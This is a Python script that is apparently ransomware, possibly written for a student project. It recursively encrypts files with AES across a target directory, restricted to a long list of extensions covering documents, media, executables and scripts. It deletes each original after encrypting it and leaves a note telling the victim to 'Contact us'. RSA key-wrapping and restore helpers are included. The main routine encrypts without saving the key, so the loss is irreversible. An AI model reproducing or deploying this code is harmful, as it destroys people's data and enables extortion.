import os
import random
import time
import threading
import logging
import platform
import ctypes
import sys
from Crypto.Cipher import AES
from Crypto.Random import get_random_bytes
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_OAEP


log_filename = 'log.txt'
key_len = 32


logging.basicConfig(filename=log_filename, level=logging.ERROR, format='%(asctime)s - %(levelname)s - %(message)s')



def chk_k(k):
    if len(k) != key_len:
        raise ValueError("Invalid key length!")


def prc_f(f, k):
    try:
        chk_k(k)
        
        with open(f, 'rb') as fo:
            data = fo.read()

        cipher = AES.new(k, AES.MODE_EAX)
        ct, tag = cipher.encrypt_and_digest(data)

        with open(f + ".enc", 'wb') as ef:
            [ef.write(x) for x in (cipher.nonce, tag, ct)]

        os.remove(f)
        print(f"File '{f}' encrypted and removed.")
    except FileNotFoundError:
        logging.error(f"File not found: {f}")
    except PermissionError:
        logging.error(f"Permission denied: {f}")
    except ValueError as ve:
        logging.error(f"Validation error: {ve}")
    except Exception as e:
        logging.error(f"Error encrypting {f}: {e}")


def dcr_f(f, k):
    try:
        chk_k(k)
        with open(f, 'rb') as ef:
            nonce, tag, ct = [ef.read(x) for x in (16, 16, -1)]
            cipher = AES.new(k, AES.MODE_EAX, nonce=nonce)
            data = cipher.decrypt_and_verify(ct, tag)

        with open(f.replace(".enc", ""), 'wb') as of:
            of.write(data)
        print(f"File '{f}' decrypted.")
    except FileNotFoundError:
        logging.error(f"File not found: {f}")
    except PermissionError:
        logging.error(f"Permission denied: {f}")
    except ValueError as ve:
        logging.error(f"Validation error: {ve}")
    except Exception as e:
        logging.error(f"Error decrypting {f}: {e}")


def gn_k():
    return get_random_bytes(key_len)


def ld_puk(p):
    try:
        with open(p, 'rb') as f:
            puk = RSA.import_key(f.read())
        return puk
    except Exception as e:
        logging.error(f"Error loading RSA key: {e}")


def enc_k(symk, rsapub):
    try:
        crsa = PKCS1_OAEP.new(rsapub)
        return crsa.encrypt(symk)
    except Exception as e:
        logging.error(f"Error key: {e}")


def ld_prk(p):
    try:
        with open(p, 'rb') as f:
            prk = RSA.import_key(f.read())
        return prk
    except Exception as e:
        logging.error(f"Error loading RSA private key: {e}")


def dcr_k(enc_symk, rsapriv):
    try:
        crsa = PKCS1_OAEP.new(rsapriv)
        return crsa.decrypt(enc_symk)
    except Exception as e:
        logging.error(f"Error key: {e}")


def ld_ext(p):
    try:
        with open(p, 'r') as f:
            ext = f.read().splitlines()
        return tuple(ext)
    except Exception as e:
        logging.error(f"Error loading extensions: {e}")
        return ()


def inf_d(d, k, ext):
    try:
        ths = []
        for r, dirs, fs in os.walk(d):
            for f in fs:
                fp = os.path.join(r, f)
                if not f.endswith(".enc") and f.lower().endswith(ext):
                    t = threading.Thread(target=prc_f, args=(fp, k))
                    ths.append(t)
                    t.start()
                    # time.sleep(random.uniform(1, 2)) 

        for t in ths:
            t.join()

        msg = "".join(["#  Contact", " us at ", "email@example.com"])
        with open(os.path.join(d, "good_NOTE.txt"), "w") as rf:
            rf.write(msg)
        print("Good note created.")
    except Exception as e:
        logging.error(f"Error during: {e}")


def rst_f(d, k):
    try:
        for r, dirs, fs in os.walk(d):
            for f in fs:
                if f.endswith(".enc"):
                    dcr_f(os.path.join(r, f), k)
    except Exception as e:
        logging.error(f"Error restoring files: {e}")

### Main
if __name__ == "__main__": 
    

    chave_aes = gn_k()
    
    extensoes = ('.txt', '.pdf', '.jpg', '.docx', '.xlsx', '.pptx', '.csv', '.zip', '.rar', '.mp3', '.mp4', '.avi', '.mkv', '.exe', '.dll', '.sys', '.bat', '.sh', '.py', '.js', '.html', '.css', 'doc', 'docx', 'xls', 'xlsx', 'ppt', 'pptx', 'pdf', 'txt', 'jpg', 'jpeg', 'png', 'bmp', 'gif', 'zip', 'rar', '7z', 'mp3', 'mp4', 'avi', 'mkv', 'exe', 'dll', 'sys', 'bat', 'sh', 'py', 'js', 'html', 'css', 'png', 'txt')
    
    diretorio_alvo = "D:\\TCC\\test\\"
    inf_d(diretorio_alvo, chave_aes, extensoes)
    print("Processo concluído.")
